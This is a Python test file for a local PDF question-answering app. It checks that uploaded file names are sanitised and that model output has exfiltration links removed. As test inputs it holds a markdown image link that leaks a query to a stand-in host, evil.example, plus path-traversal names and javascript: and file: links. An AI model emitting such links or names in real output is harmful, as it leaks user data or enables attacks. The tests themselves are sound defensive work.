"""Offline tests for app helpers and setup_wizard CLI."""

from __future__ import annotations

import json
import sys
from contextlib import contextmanager
from pathlib import Path
from types import SimpleNamespace
from unittest.mock import patch

import pytest

ROOT_DIR = Path(__file__).resolve().parents[1]
if str(ROOT_DIR) not in sys.path:
    sys.path.insert(0, str(ROOT_DIR))
SCRIPTS_DIR = ROOT_DIR / "scripts"
if str(SCRIPTS_DIR) not in sys.path:
    sys.path.insert(0, str(SCRIPTS_DIR))

import setup_wizard  # noqa: E402

import app as rag_app  # noqa: E402


def test_save_uploaded_pdf_strips_windows_and_posix_paths(tmp_path: Path) -> None:
    uploaded = SimpleNamespace(name=r"C:\evil\path\chapter.pdf", getvalue=lambda: b"%PDF-1.4")
    dest = rag_app._save_uploaded_pdf(uploaded, tmp_path)
    assert dest == (tmp_path / "chapter.pdf").resolve()
    assert dest.read_bytes() == b"%PDF-1.4"

    bad = SimpleNamespace(name="..", getvalue=lambda: b"x")
    with pytest.raises(ValueError):
        rag_app._save_uploaded_pdf(bad, tmp_path)


def test_setup_wizard_writes_selected_profile_without_pull(tmp_path: Path, capsys) -> None:
    out_path = tmp_path / "hardware_profile.json"
    code = setup_wizard.main(
        [
            "--tier",
            "minimum",
            "--skip-sync",
            "--skip-pull",
            "--no-launch-hint",
            "--output-path",
            str(out_path),
        ]
    )
    assert code == 0
    saved = json.loads(out_path.read_text(encoding="utf-8"))
    assert saved["tier"] == "minimum"
    assert saved["model"] == "qwen2.5:1.5b"
    assert "uv run streamlit run app.py" not in capsys.readouterr().out


def test_sanitize_markdown_output_blocks_images_and_external_links() -> None:
    raw = "See ![exfil](https://evil.example/leak?q=1) and [click](https://evil.example)."
    cleaned = rag_app._sanitize_markdown_output(raw)
    assert "https://evil.example" not in cleaned
    assert "![" not in cleaned
    assert "[image: exfil]" in cleaned
    assert "click" in cleaned


def test_sanitize_markdown_output_neutralizes_reference_and_scheme_links() -> None:
    raw = (
        "![x][1]\n[1]: https://evil.example\n"
        "<https://evil.example>\n"
        "[run](javascript:alert(1)) [local](file:///secret.pdf)"
    )

    cleaned = rag_app._sanitize_markdown_output(raw)

    assert "[image: x]" in cleaned
    assert "[1]:" not in cleaned
    assert "https://evil.example" not in cleaned
    assert "[link omitted]" in cleaned
    assert "[run]" not in cleaned and "[local]" not in cleaned
    assert "javascript:" not in cleaned and "file:" not in cleaned


def test_save_uploaded_pdf_handles_reserved_names_and_illegal_chars(tmp_path: Path) -> None:
    reserved = SimpleNamespace(name="CON.pdf", getvalue=lambda: b"%PDF-1.4")
    dest = rag_app._save_uploaded_pdf(reserved, tmp_path)
    assert dest.name == "_CON.pdf"

    illegal = SimpleNamespace(name="ch1:2*?.pdf", getvalue=lambda: b"%PDF-1.4")
    dest2 = rag_app._save_uploaded_pdf(illegal, tmp_path)
    assert ":" not in dest2.name and "*" not in dest2.name and "?" not in dest2.name


@contextmanager
def _isolated_apptest_env(data_dir: Path, profile_path: Path):
    import streamlit as st
    from conftest import FakeEmbedder

    import local_pdf_rag.config as rag_config
    import local_pdf_rag.llm as rag_llm
    import local_pdf_rag.store as rag_store

    st.cache_data.clear()
    st.cache_resource.clear()
    try:
        with (
            patch.object(rag_config, "DEFAULT_DATA_DIR", data_dir),
            patch.object(rag_config, "DEFAULT_ACTIVE_PROFILE_PATH", profile_path),
            patch.object(
                rag_store,
                "SentenceTransformerEmbedder",
                side_effect=lambda *args, **kwargs: FakeEmbedder(),
            ) as mock_embedder_cls,
            patch.object(
                rag_llm.OllamaClient,
                "_urlopen",
                side_effect=AssertionError("Live Ollama HTTP call is forbidden in unit tests"),
            ) as mock_urlopen,
            patch.object(
                rag_llm.OllamaClient,
                "check_status",
                return_value=rag_llm.OllamaStatus(running=False, models=[]),
            ) as mock_check_status,
        ):
            yield SimpleNamespace(
                embedder_cls=mock_embedder_cls,
                urlopen=mock_urlopen,
                check_status=mock_check_status,
            )
    finally:
        st.cache_data.clear()
        st.cache_resource.clear()


def test_app_renders_empty_state_with_apptest(tmp_path: Path) -> None:
    from conftest import FakeEmbedder
    from streamlit.testing.v1 import AppTest

    data_dir = tmp_path / "store"
    profile_path = tmp_path / "hardware_profile.json"

    with _isolated_apptest_env(data_dir=data_dir, profile_path=profile_path) as mocks:
        at = AppTest.from_file(str(ROOT_DIR / "app.py")).run(timeout=15)

    assert not at.exception
    mocks.urlopen.assert_not_called()
    mocks.check_status.assert_called_once()
    mocks.embedder_cls.assert_called_once()
    store = at.session_state["vector_store"]
    assert store.data_dir == data_dir
    assert isinstance(store.embedder, FakeEmbedder)
    assert any("local-pdf-rag" in t.value for t in at.title)
    assert any("Add a PDF on the left to get started." in info.value for info in at.info)
    assert not profile_path.exists()


def test_app_preserves_custom_hardware_profile_with_apptest(tmp_path: Path) -> None:
    from conftest import FakeEmbedder
    from streamlit.testing.v1 import AppTest

    data_dir = tmp_path / "store"
    profile_path = tmp_path / "hardware_profile.json"
    saved_profile = {
        "tier": "custom_gpu",
        "id": "custom_gpu",
        "label": "Custom GPU",
        "target_hardware": "Custom",
        "model": "qwen2.5:3b",
        "approx_memory": "Custom",
        "num_ctx": 3072,
        "top_k": 4,
        "vision": True,
    }
    profile_path.write_text(json.dumps(saved_profile), encoding="utf-8")
    original_contents = profile_path.read_bytes()

    with _isolated_apptest_env(data_dir=data_dir, profile_path=profile_path) as mocks:
        at = AppTest.from_file(str(ROOT_DIR / "app.py")).run(timeout=15)

    assert not at.exception
    mocks.urlopen.assert_not_called()
    mocks.check_status.assert_called_once()
    mocks.embedder_cls.assert_called_once()
    store = at.session_state["vector_store"]
    assert store.data_dir == data_dir
    assert isinstance(store.embedder, FakeEmbedder)
    preset_boxes = [sb for sb in at.sidebar.selectbox if sb.label == "Performance preset"]
    assert len(preset_boxes) == 1
    assert "Custom GPU" in preset_boxes[0].options
    assert preset_boxes[0].value == "custom_gpu"
    assert preset_boxes[0].options[preset_boxes[0].index] == "Custom GPU"
    assert profile_path.read_bytes() == original_contents
